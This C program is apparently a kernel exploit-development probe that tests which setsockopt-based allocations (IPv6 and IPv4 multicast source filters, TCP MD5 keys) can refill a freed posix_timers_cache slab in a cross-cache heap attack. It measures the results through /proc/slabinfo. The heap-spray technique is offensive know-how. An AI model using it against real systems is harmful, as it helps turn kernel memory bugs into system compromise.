/* Order-1 / order-0 controlled-content medium hunt for the 98260 cross-cache.
 *
 * The reclaim target is one order-1 (8 KiB) posix_timers_cache slab.  An
 * order-3 spray (kmalloc-8k skb, kmalloc-1k/2k tty) only ever reaches it if the
 * freed 8 KiB block happens to coalesce to exactly order 3 *and* free_area[3]
 * is otherwise empty -- in practice the 470 slabs freed by the prefill coalesce
 * into multi-MB order-9 blocks and never get taken.  What we want instead is a
 * medium whose slab is the *same order*: then the just-freed block is at the
 * head of free_area[1] and the very next slab allocation of that cache takes it.
 *
 * Candidates:
 *   v6msf  IPV6_MSFILTER with gf_numsrc sources
 *          -> ip6_mc_sf_socklist = 8 + 16*n bytes, kmalloc-256 at n = 15
 *             (order-1, 32 objs/slab), content = 16-byte IPv6 addresses
 *   md5    TCP_MD5SIG
 *          -> tcp_md5sig_key (~120 bytes), kmalloc-128 (order-0, 32 objs/page)
 *   ip4msf IP_MSFILTER with <=10 sources -> ip_sf_socklist 8+4n, kmalloc-64
 *
 * Usage: m256probe <mode> <count> [numsrc]
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#define MAXN 400
#define MAXL 600
static char A[MAXN][MAXL], B[MAXN][MAXL], NA[MAXN][96];
static long ACT[MAXN], NUM[MAXN], SLB[MAXN], A2[MAXN], N2[MAXN], S2[MAXN];

static int parse(char buf[MAXN][MAXL], char nm[MAXN][96], long *act, long *num,
                 long *slab)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    int n = 0;
    if (!f)
        return 0;
    while (n < MAXN && fgets(buf[n], MAXL, f)) {
        unsigned a, u, sz, op, pp, as, ns;
        char s[96];
        if (buf[n][0] == '#')
            continue;
        if (sscanf(buf[n], "%95s %u %u %u %u %u : tunables %*u %*u %*u "
                            ": slabdata %u %u", s, &a, &u, &sz, &op, &pp, &as,
                   &ns) == 8) {
            snprintf(nm[n], sizeof nm[0], "%s", s);
            act[n] = (long)a;
            num[n] = (long)u;
            slab[n] = (long)ns;
        } else {
            nm[n][0] = 0;
            act[n] = num[n] = slab[n] = -1;
        }
        n++;
    }
    fclose(f);
    return n;
}

struct group_filter_u {
    unsigned int gf_interface;
    struct sockaddr_storage gf_group;
    unsigned int gf_fmode;
    unsigned int gf_numsrc;
    struct sockaddr_storage gf_slist[64];
};

#define MCAST_MSFILTER 48
#define IP_MSFILTER 41
struct ip_msfilter_u {
    struct in_addr imsf_multiaddr;
    struct in_addr imsf_interface;
    unsigned int imsf_fmode;
    unsigned int imsf_numsrc;
    struct in_addr imsf_slist[10];
};
#define MCAST_INCLUDE 1

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "v6msf";
    int n = argc > 2 ? atoi(argv[2]) : 40;
    int numsrc = argc > 3 ? atoi(argv[3]) : 15;
    static int fd[2048];
    int ok = 0, i, last = 0, nb, na, ifidx = 1;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (n > 2000)
        n = 2000;

    nb = parse(A, NA, ACT, NUM, SLB);

    /* find an interface that exists + is up */
    for (i = 1; i < 16; i++) {
        if (if_nametoindex("wlan0") == (unsigned)i) {
            ifidx = i;
            break;
        }
    }
    if (argc > 4)
        ifidx = atoi(argv[4]);

    for (i = 0; i < n; i++) {
        if (!strcmp(mode, "v6msf")) {
            int s = socket(AF_INET6, SOCK_DGRAM, 0);
            struct ipv6_mreq mreq;
            struct group_filter_u gf;
            int rc;

            if (s < 0) {
                last = errno;
                break;
            }
            memset(&mreq, 0, sizeof mreq);
            inet_pton(AF_INET6, "ff3e::1234", &mreq.ipv6mr_multiaddr);
            mreq.ipv6mr_interface = ifidx;
            rc = setsockopt(s, IPPROTO_IPV6, IPV6_JOIN_GROUP, &mreq,
                            sizeof mreq);
            if (rc < 0) {
                last = errno;
                close(s);
                break;
            }
            memset(&gf, 0, sizeof gf);
            gf.gf_interface = ifidx;
            ((struct sockaddr_in6 *)&gf.gf_group)->sin6_family = AF_INET6;
            ((struct sockaddr_in6 *)&gf.gf_group)->sin6_addr =
                mreq.ipv6mr_multiaddr;
            gf.gf_fmode = MCAST_INCLUDE;
            gf.gf_numsrc = (unsigned)numsrc;
            for (int k = 0; k < numsrc; k++) {
                struct sockaddr_in6 *s6 = (struct sockaddr_in6 *)&gf.gf_slist[k];
                s6->sin6_family = AF_INET6;
                memset(&s6->sin6_addr, 0, 16);
                memcpy(&s6->sin6_addr, &k, 4);
                s6->sin6_addr.s6_addr[15] = (unsigned char)(0x40 + k);
            }
            rc = setsockopt(s, IPPROTO_IPV6, MCAST_MSFILTER, &gf,
                            sizeof(struct group_filter_u) -
                                (64 - numsrc) * sizeof(struct sockaddr_storage));
            if (rc < 0) {
                last = errno;
                close(s);
                break;
            }
            fd[ok++] = s;
        } else if (!strcmp(mode, "md5")) {
            int s = socket(AF_INET, SOCK_STREAM, 0);
            struct {
                struct sockaddr_in tcpm_addr;
                unsigned char tcpm_flags;
                unsigned char tcpm_prefixlen;
                unsigned short tcpm_keylen;
                unsigned int tcpm_ifindex;
                unsigned char tcpm_key[80];
            } mk;
            if (s < 0) {
                last = errno;
                break;
            }
            memset(&mk, 0, sizeof mk);
            mk.tcpm_addr.sin_family = AF_INET;
            mk.tcpm_addr.sin_addr.s_addr = htonl(0x0a000001u + (unsigned)i);
            mk.tcpm_keylen = 80;
            memset(mk.tcpm_key, 0x41, 80);
            if (setsockopt(s, IPPROTO_TCP, TCP_MD5SIG, &mk, sizeof mk) < 0) {
                last = errno;
                close(s);
                break;
            }
            fd[ok++] = s;
        } else if (!strcmp(mode, "ip4msf")) {
            int s = socket(AF_INET, SOCK_DGRAM, 0);
            struct ip_msfilter_u mf;
            int rc;
            if (s < 0) {
                last = errno;
                break;
            }
            memset(&mf, 0, sizeof mf);
            inet_pton(AF_INET, "239.1.2.3", &mf.imsf_multiaddr);
            mf.imsf_interface.s_addr = htonl(INADDR_ANY);
            mf.imsf_fmode = MCAST_INCLUDE;
            mf.imsf_numsrc = (unsigned)numsrc;
            for (int k = 0; k < numsrc; k++)
                mf.imsf_slist[k].s_addr = htonl(0x0a000001u + (unsigned)k);
            rc = setsockopt(s, IPPROTO_IP, IP_MSFILTER, &mf,
                            sizeof mf - (10 - numsrc) * sizeof(struct in_addr));
            if (rc < 0) {
                last = errno;
                close(s);
                break;
            }
            fd[ok++] = s;
        }
    }
    usleep(200000);

    na = parse(B, NA, A2, N2, S2);
    printf("mode=%s want=%d ok=%d last_errno=%d(%s) ifidx=%d numsrc=%d\n", mode,
           n, ok, last, last ? strerror(last) : "-", ifidx, numsrc);
    for (i = 0; i < nb && i < na; i++) {
        if (!NA[i][0])
            continue;
        if (ACT[i] != A2[i] || NUM[i] != N2[i] || SLB[i] != S2[i])
            printf("  %-20s active %6ld -> %6ld  objs %6ld -> %6ld  slabs %5ld"
                   " -> %5ld  | %s", NA[i], ACT[i], A2[i], NUM[i], N2[i], SLB[i],
                   S2[i], B[i]);
    }
    for (i = 0; i < ok; i++)
        close(fd[i]);
    return 0;
}
